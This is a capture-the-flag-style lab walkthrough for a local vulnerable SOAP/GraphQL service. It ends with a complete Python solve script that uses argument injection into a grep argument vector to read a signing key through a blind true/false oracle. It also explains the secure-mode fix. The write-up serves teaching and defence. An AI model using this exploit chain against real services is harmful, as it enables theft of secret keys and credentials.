# Walkthrough — Legacy agent service: an inventory sync that only says in sync

**Account:** `marcus.chen` (Operator) · **APIs:** SOAP `http://127.0.0.1:8480/soap/InventorySync?wsdl` and GraphQL
`http://127.0.0.1:8480/graphql` · **Worker:** `sync-agent-01` (Debian, no shell: `grep` with an argument vector) ·
**Level:** Insane

## The chain

| Step | What | API |
|---|---|---|
| 1 | Find the way in: a sync without a ticket faults — the ops console issues tickets per host | SOAP |
| 2 | Find the ticket on a GraphQL `Host` field through introspection, and get one for `db-01` | GraphQL (another API) |
| 3 | Sync with the ticket: the reply is only `inSync`; a wrong `ConfirmSync` names the key file | SOAP |
| 4 | Add the key file as one more filter: grep searches it too, and `inSync` answers a question about it | SOAP (the key step) |
| 5 | Script 48 questions and prove the key with `ConfirmSync` | SOAP |

Techniques: **blind** injection (a boolean oracle) and **argument injection** (an extra operand inside an argument
vector).

## 1. The way in: no ticket

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account**) and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/InventorySync?wsdl"
   ```

   Namespace `urn:nexaops:agent:inventory:v1`, SOAP 1.1: `SyncInventory(ticket, filters)` — `filters` is an
   `ArrayOfString` (`<filters><item>…</item></filters>`) — and `ConfirmSync(ticket, signature)`. The documentation
   says: *Sync tickets are issued per host by the ops console.* Save as `sync.xml`:

   ```xml
   <s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:i="urn:nexaops:agent:inventory:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><i:SyncInventory><filters><item>postgresql</item></filters></i:SyncInventory></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s "$NX/soap/InventorySync" -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:inventory:v1/SyncInventory"' --data-binary @sync.xml
   # <faultstring>A valid sync ticket is required; the ops console issues sync tickets per host.</faultstring>
   # <detail><message>Sync tickets come from the ops console (POST /graphql), one per host, and are valid for
   #   15 minutes.</message></detail>
   ```

## 2. A ticket from the ops console

2. No console page shows a sync ticket. Ask the GraphQL schema what a host has:

   ```bash
   G() { curl -s "$NX/graphql" -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' -d "$1"; }
   G '{"query":"{ __type(name: \"Host\") { fields { name description type { name } } } }"}'
   # ... {"name":"syncTicket","description":"Issues a ticket for this host's inventory sync with the monitoring
   #      agents (InventorySync service).","type":{"name":"SyncTicket"}} ...
   G '{"query":"{ host(name: \"db-01\") { hostname syncTicket { ticket expiresAt } } }"}'
   # {"data":{"host":{"hostname":"db-01","syncTicket":{"ticket":"IST-5f1c0a9e2b7d4c36","expiresAt":"..."}}}}
   ```

   A ticket is valid for one host for 15 minutes and can be used for many syncs. Hosts without an inventory on the
   agent (the Windows servers, for example) answer a field error.

## 3. What a sync answers

3. With `<ticket>IST-5f1c0a9e2b7d4c36</ticket>` before `<filters>`:

   | filters | inSync |
   |---|---|
   | `postgresql` | `true` |
   | `redis-server` | `false` |
   | `postgresql`, `nginx` | `false` (!) |
   | `/etc/passwd` or `../x` | fault: *Filters may not contain '..' or start with '/'.* |

   Nothing but true or false comes back. Two filters that both look present answer `false`: the second filter is not
   treated as a pattern. The refusal names paths — the filters end up where paths matter. The inventory is matched
   by a program run with the filters as its arguments: `grep -c <filters> inventory/db-01.csv` fits every answer
   (grep's first non-option argument is the pattern, every other one a file; a missing file is an error, and an
   error makes the exit status non-zero).

4. `ConfirmSync` with any signature (`<signature>000000000000</signature>`):

   ```xml
   <faultstring>The signature does not match the sync signing key of sync-agent-01.</faultstring>
   <detail><message>The signature is the content of conf/sync-signing.key on the agent (12 hexadecimal
   characters).</message></detail>
   ```

## 4. One more file for grep

5. `conf/sync-signing.key` is relative and has no `..`: the filter check lets it through. As the third filter it is
   one more file for grep to search, and `inSync` is true when **any** file has a matching line. `-e` makes the next
   filter the pattern. The inventory lines all contain commas, so a fully anchored pattern of 12 hexadecimal
   characters can only match the key:

   ```xml
   <filters>
     <item>-e</item>
     <item>^[01234567][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]$</item>
     <item>conf/sync-signing.key</item>
   </filters>
   ```

   The worker runs `["grep", "-c", "-e", "^[01234567]…$", "conf/sync-signing.key", "inventory/db-01.csv"]`.
   `inSync: true` means "the key's first character is one of 0–7". Check the oracle with an always-true set
   (`[0-9a-f]`) and an always-false one (`[xyz]`) first.

6. Halving the candidates `0123456789abcdef` four times finds one character; for the next one, put the characters
   found so far after `^` and shorten the tail by one `[0-9a-f]`. 12 characters take 48 requests.

## 5. Prove it

7. `ConfirmSync` with the 12 characters:

   ```xml
   <i:ConfirmSync><ticket>IST-5f1c0a9e2b7d4c36</ticket><signature>3fa80c1e9b27</signature></i:ConfirmSync>
   <!-- ...<host>db-01</host><confirmed>true</confirmed>... -->
   ```

One oracle request as raw HTTP:

```http
POST /soap/InventorySync HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:inventory:v1/SyncInventory"

<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:i="urn:nexaops:agent:inventory:v1">
  <s:Header>...WS-Security UsernameToken...</s:Header>
  <s:Body><i:SyncInventory><ticket>IST-5f1c0a9e2b7d4c36</ticket><filters><item>-e</item>
    <item>^3[01234567][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]$</item>
    <item>conf/sync-signing.key</item></filters></i:SyncInventory></s:Body>
</s:Envelope>
```

## How completion is detected

The key is rotated on every reset and no operation ever returns it. The worker marks the lab solved when
`ConfirmSync` (`sync.confirm` on `sync-agent-01`) is called with the right key in vulnerable mode: giving it proves
it was read through the sync answers.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (this resets the key and drops the tickets).
2. The GraphQL ticket still works, and `postgresql` still answers `inSync: true` (several plain filters now work
   too: each one is a pattern).
3. Every oracle request gets a fault: *Filters may only contain letters, digits, dots, dashes and underscores (at
   most 64 characters).* The solution script stops at its first question.

## Why the fix works

```python
if not all(FILTER_RE.fullmatch(value) for value in filters):   # [A-Za-z0-9._-]{1,64}
    raise UserError(FILTER_RULE)
argv = ["grep", "-c"]
for value in filters:
    argv += ["-e", value]                                       # every filter is a pattern, never an option or a file
res = ctx.run([*argv, "--", f"inventory/{host}.csv"])           # `--`: the inventory is the only file
```

An argument vector stops the shell, not the program: grep still decides what each argument means. `-e` and `--`
give every caller value a position that can only be data. The boolean answer was enough to read the key: hiding
output never made the injection harmless.

## Solution script

`solve.py` in this lab's folder runs the whole chain with the Python standard library: the fault, the GraphQL
ticket, the key file named by `ConfirmSync`, the oracle check, 48 questions and the confirmation.

```bash
python3 solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 53 solution: read sync-agent-01's sync signing key through inventory syncs, one true/false answer at a time.

    python3 solve.py [--url http://127.0.0.1:8480]

The chain: the legacy InventorySync SOAP service needs a sync ticket that only the ops console issues (GraphQL
`host(name) { syncTicket }`, visible in introspection). SyncInventory runs `grep -c <filters> inventory/<host>.csv`
with an argument vector and answers only inSync (the exit status). The filter check refuses '..' and a leading
'/', but a filter after the pattern is one more file for grep: `-e ^<prefix>[<set>]...$ conf/sync-signing.key`
asks whether the key matches. 12 characters x 4 questions read the key, and ConfirmSync proves it.
Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
HOST = "db-01"
HEX = "0123456789abcdef"
LENGTH = 12


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def send(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()


def fault(text):
    message = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
    detail = re.search(r"<detail><message>(.*?)</message></detail>", text, re.S)
    return " ".join(m.group(1) for m in (message, detail) if m)


class InventorySync:
    def __init__(self, base, key):
        status, wsdl = send("GET", f"{base}/soap/InventorySync?wsdl")
        namespace = re.search(r'targetNamespace="([^"]+)"', wsdl) if status == 200 else None
        if not namespace or "SyncInventory" not in wsdl:
            fail("no InventorySync WSDL")
        self.base, self.key, self.ns, self.ticket = base, key, namespace.group(1), ""

    def call(self, operation, inner):
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:i="{self.ns}"><s:Header>'
                    f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>marcus.chen'
                    f"</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password></wsse:UsernameToken>"
                    f"</wsse:Security></s:Header><s:Body><i:{operation}>{inner}</i:{operation}></s:Body></s:Envelope>")
        return send("POST", f"{self.base}/soap/InventorySync", envelope.encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{self.ns}/{operation}"'})

    def sync(self, filters):
        items = "".join(f"<item>{escape(value)}</item>" for value in filters)
        ticket = f"<ticket>{self.ticket}</ticket>" if self.ticket else ""
        status, text = self.call("SyncInventory", f"{ticket}<filters>{items}</filters>")
        if status != 200:
            fail(f"SyncInventory refused the filters ({status}): {fault(text)}")
        return "<inSync>true</inSync>" in text

    def ask(self, found, chars, key_file):
        """Does the key file hold <found>, then one of <chars>, then the rest of the 12 characters?"""
        pattern = "^" + found + "[" + chars + "]" + "[0-9a-f]" * (LENGTH - len(found) - 1) + "$"
        return self.sync(["-e", pattern, key_file])

    def confirm(self, signature):
        return self.call("ConfirmSync", f"<ticket>{self.ticket}</ticket><signature>{signature}</signature>")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")
    service = InventorySync(base, key)

    # 1. The way in: a sync without a ticket says the ops console issues them.
    status, text = service.call("SyncInventory", "<filters><item>postgresql</item></filters>")
    if status != 500 or "ops console" not in text:
        fail(f"expected a fault about sync tickets ({status})")
    print(f"[+] SyncInventory without a ticket: {fault(text)}")

    # 2. The ops console (GraphQL) has the ticket on a Host field the pages never ask for.
    status, text = send("POST", f"{base}/graphql",
                        json.dumps({"query": "query($h: String!) { host(name: $h) { hostname syncTicket "
                                             "{ ticket expiresAt } } }", "variables": {"h": HOST}}).encode(),
                        {"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    ticket = ((json.loads(text).get("data") or {}).get("host") or {}).get("syncTicket") if status == 200 else None
    if not ticket:
        fail(f"no sync ticket for {HOST} ({status}): {text[:300]}")
    service.ticket = ticket["ticket"]
    print(f"[+] GraphQL host({HOST}).syncTicket -> {service.ticket} (until {ticket['expiresAt']})")

    # 3. A normal sync answers only true or false; a wrong signature names the key file.
    if not service.sync(["postgresql"]) or service.sync(["redis-server"]):
        fail("a normal inventory sync did not answer as expected")
    status, text = service.confirm("000000000000")
    key_file = re.search(r"(conf/[A-Za-z0-9._-]+\.key)", text)
    if status != 500 or not key_file:
        fail(f"expected ConfirmSync to name the key file ({status})")
    key_file = key_file.group(1)
    print(f"[+] inSync answers true/false; ConfirmSync: {fault(text)}")

    # 4. A filter after the pattern is one more file for grep: is the answer the key file's?
    if not service.ask("", HEX, key_file) or service.ask("", "xyz", key_file):
        fail("the filters do not decide the answer (always-true / always-false questions)")
    print(f"[+] the filters decide the answer: -e <pattern> {key_file}")

    # 5. Read the 12 hexadecimal characters, halving the candidates each time.
    secret = ""
    for position in range(1, LENGTH + 1):
        candidates = HEX
        while len(candidates) > 1:
            half = candidates[: len(candidates) // 2]
            candidates = half if service.ask(secret, half, key_file) else candidates[len(half):]
        secret += candidates
        print(f"    sync-signing.key[{position:2d}] = {candidates}   ({secret})")

    # 6. Prove it with ConfirmSync.
    status, text = service.confirm(secret)
    if status != 200 or "<confirmed>true</confirmed>" not in text:
        fail(f"ConfirmSync did not accept {secret} ({status}): {fault(text)}")
    print(f"[+] sync signing key of sync-agent-01: {secret} (accepted by ConfirmSync)")


if __name__ == "__main__":
    main()
```
